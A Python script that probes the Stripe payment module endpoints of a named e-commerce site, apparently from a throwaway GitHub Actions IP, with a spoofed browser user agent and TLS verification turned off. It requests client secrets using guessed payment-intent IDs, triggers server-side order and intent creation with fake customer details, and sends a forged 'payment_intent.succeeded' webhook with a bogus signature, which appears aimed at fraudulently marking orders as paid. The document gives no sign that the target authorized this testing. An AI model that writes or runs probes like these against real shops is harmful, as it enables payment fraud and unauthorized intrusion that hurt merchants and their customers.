#!/usr/bin/env python3
"""Probe Stripe module surface of subsonic.com from a GitHub Actions fresh IP."""
import json,ssl,socket,re,time,sys
IP='57.128.124.17'; HOST='subsonic.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
def http(meth,path,body=None,hdrs=None,timeout=30,cookies=None):
    data=body.encode() if isinstance(body,str) else (body or b'')
    h={'Host':HOST,'User-Agent':UA,'Accept':'*/*','Accept-Encoding':'identity','Connection':'close'}
    if body is not None:
        h['Content-Type']='application/json'; h['Content-Length']=str(len(data))
    if cookies: h['Cookie']='; '.join('%s=%s'%(k,v) for k,v in cookies.items())
    for k,v in (hdrs or {}).items(): h[k]=v
    req=('%s %s HTTP/1.1\r\n'%(meth,path))+''.join('%s: %s\r\n'%(k,v) for k,v in h.items())+'\r\n'
    try:
        sock=socket.create_connection((IP,443),timeout=timeout)
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        ctx.set_alpn_protocols(['http/1.1'])
        s=ctx.wrap_socket(sock,server_hostname=HOST); s.sendall(req.encode()+data)
        buf=b''
        while True:
            ch=s.recv(65536)
            if not ch: break
            buf+=ch
            if len(buf)>3_000_000: break
        s.close()
        head,_,rest=buf.partition(b'\r\n\r\n'); lines=head.decode('latin-1').split('\r\n')
        m=re.match(r'HTTP/\d\.\d (\d+)',lines[0]); code=int(m.group(1)) if m else -1
        newc={}
        for l in lines:
            if l.lower().startswith('set-cookie'):
                kv=l.split(':',1)[1].strip().split(';')[0]
                if '=' in kv:
                    k,v=kv.split('=',1); newc[k.strip()]=v.strip()
        hl='\n'.join(lines).lower()
        if 'transfer-encoding: chunked' in hl:
            out=b''; p=rest
            while True:
                i=p.find(b'\r\n')
                if i<0: break
                try: n=int(p[:i].split(b';')[0],16)
                except: break
                if n==0: break
                out+=p[i+2:i+2+n]; p=p[i+2+n+2:]
            rest=out
        return code,rest.decode('utf-8','replace'),newc
    except Exception as e:
        return -1,'ERR:'+str(e)[:120],{}

ck={}
code,txt,nc=http('GET','/fr/',timeout=40)
print('GET /fr/ ->',code,'len',len(txt)); ck.update(nc)
print('cookies:',list(ck))

def show(label,code,txt,limit=700):
    print('\n===== %s ====='%label)
    print('code',code,'len',len(txt))
    print(txt[:limit])

# createElements with cart session
code,txt,nc=http('POST','/fr/module/stripe_official/createElements',body='{}',cookies=ck); ck.update(nc)
show('createElements {}',code,txt)

# createElements with an idempotency key input (if any)
code,txt,nc=http('POST','/fr/module/stripe_official/createElements',body=json.dumps({'payment_option':'card','id_payment_method':'pm_card_visa'}),cookies=ck); ck.update(nc)
show('createElements payment_option',code,txt)

# getClientSecret attempt with arbitrary PI + idempotency
for pi in ['pi_3Qtest00000000000000001','pi_1']:
    code,txt,nc=http('GET','/fr/module/stripe_official/getClientSecret?paymentIntentId=%s&idempotencyKey=1_x'%pi,cookies=ck); ck.update(nc)
    show('getClientSecret %s'%pi,code,txt,300)

# calculateShipping product flow
body=json.dumps({'shippingAddress':{'country':'FR','postal_code':'69000','city':'Lyon','line1':'1 rue test'},'productId':707,'idProductAttribute':0,'productQuantity':1,'expressCheckoutType':'product'})
code,txt,nc=http('POST','/fr/module/stripe_official/calculateShipping',body=body,cookies=ck); ck.update(nc)
show('calculateShipping product',code,txt)

# createIntent product flow (server-side creates customer+order, returns intent incl client_secret)
evt={'billingDetails':{'name':'Test Probe','email':'probe.stripe.test@example.com','address':{'country':'FR','postal_code':'69000','city':'Lyon','line1':'1 rue test'}},
     'shippingAddress':{'name':'Test Probe','address':{'country':'FR','postal_code':'69000','city':'Lyon','line1':'1 rue test'}},
     'shippingRate':{'id':'1','displayName':'x','amount':0}}
body=json.dumps({'currency':'eur','event':evt,'productId':707,'productAttributeId':0,'productQuantity':1,'pageName':'product'})
code,txt,nc=http('POST','/fr/module/stripe_official/createIntent',body=body,cookies=ck,timeout=50); ck.update(nc)
show('createIntent product',code,txt,1200)

# webhook forged with fake signature
code,txt,nc=http('POST','/fr/module/stripe_official/webhook',body=json.dumps({'id':'evt_poc','object':'event','type':'payment_intent.succeeded','created':int(time.time()),'data':{'object':{'id':'pi_poc','object':'payment_intent','metadata':{'id_cart':'1','id_order':'1'}}}}),hdrs={'Stripe-Signature':'t=1,v1=deadbeef'},cookies=ck,timeout=40)
show('webhook forged',code,txt,400)
